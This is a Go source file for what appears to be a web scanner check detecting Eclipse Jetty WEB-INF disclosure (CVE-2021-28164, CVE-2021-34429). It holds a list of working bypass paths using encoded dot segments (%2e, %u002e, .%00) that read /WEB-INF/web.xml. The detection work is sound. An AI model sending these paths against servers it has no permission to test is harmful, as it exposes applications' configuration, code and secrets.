package apps

import (
	"bytes"
	"context"
	"net/http"
	"net/url"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(JettyWebInf{}) }

const (
	ruleJetty28164 = "app.jetty.cve-2021-28164"
	ruleJetty34429 = "app.jetty.cve-2021-34429"
)

// jettyBypasses are paths to /WEB-INF/web.xml that Jetty's URI
// normalization got wrong.
var jettyBypasses = []struct{ path, rule, how string }{
	// 9.4.37 and 9.4.38: an encoded "." segment (%2e) survives
	// normalization, so the resolved path starts at WEB-INF.
	{"/%2e/WEB-INF/web.xml", ruleJetty28164, "an encoded dot segment (%2e)"},
	// 9.4.37 to 9.4.42 (10.0.1 to 10.0.5, 11.0.1 to 11.0.5): the fix's own
	// gaps, a UTF-16 escape (%u002e) and a NUL after the dots.
	{"/%u002e/WEB-INF/web.xml", ruleJetty34429, "a %u002e dot segment"},
	{"/.%00/WEB-INF/web.xml", ruleJetty34429, "a dot segment ending in a NUL (.%00)"},
}

// JettyWebInf checks Eclipse Jetty for CVE-2021-28164 and CVE-2021-34429:
// paths whose dot segments are encoded slip past the WEB-INF protection,
// serving an application's deployment descriptor and, by the same path,
// its classes and libraries (its code, configuration, and secrets).
//
// On Jetty whose version doesn't rule it out, it requests
// /WEB-INF/web.xml (which must be refused) and then each bypass: a
// deployment descriptor (<web-app) through one is the finding. Reads only.
// Validated on 9.4.37, 9.4.40, and 9.4.43 in test/labs/jetty.
type JettyWebInf struct{}

func (JettyWebInf) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.jetty-webinf",
		Name: "Jetty WEB-INF disclosure (CVE-2021-28164, CVE-2021-34429)",
		Description: "On Jetty, requests /WEB-INF/web.xml through encoded dot segments (%2e, %u002e, .%00): the " +
			"deployment descriptor in the response means WEB-INF can be read. Reads only.",
		Phase: engine.PhaseActive,
		Affects: []engine.Affected{{Product: "jetty", Versions: []string{
			"9.4.37 - 9.4.42", "10.0.0 - 10.0.5", "11.0.0 - 11.0.5"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "jetty", "java", "disclosure"},
		Rules:         []string{ruleJetty28164, ruleJetty34429},
	}
}

func isWebXML(b []byte) bool { return bytes.Contains(b, []byte("<web-app")) }

func (JettyWebInf) Run(ctx context.Context, env *engine.Env) error {
	jetty := false
	for _, ex := range pages(env) {
		if strings.HasPrefix(ex.Response.Header.Get("Server"), "Jetty") {
			jetty = true
			break
		}
	}
	if !jetty {
		return nil
	}
	direct, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/WEB-INF/web.xml"}).String())
	if err != nil || isWebXML(direct.Body) {
		return nil // served anyway: not a bypass
	}
	found := map[string]bool{}
	for _, b := range jettyBypasses {
		if found[b.rule] {
			continue
		}
		if ctx.Err() != nil {
			return ctx.Err()
		}
		// Sent as written: "%u002e" isn't a valid escape to Go's URL
		// parser, and the others must not be decoded.
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, env.Target.String(), nil)
		if err != nil {
			return nil
		}
		req.URL.Opaque = b.path // the request line's path, as is
		u := env.Target.Scheme + "://" + env.Target.Host + b.path
		ex, err := env.HTTP.Do(req)
		if err != nil || ex.Response.StatusCode != http.StatusOK || !isWebXML(ex.Body) {
			continue
		}
		found[b.rule] = true
		ev := ex.Evidence()
		ev.Payload = b.path
		ev.Highlight = "<web-app"
		ev.Data = map[string]string{"shown": "WEB-INF/web.xml was served through " + b.how + "; requested directly, it was refused"}
		env.Emit(finding.Finding{RuleID: b.rule, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: "path", ParameterIn: "path"},
			Evidence: ev})
	}
	return nil
}
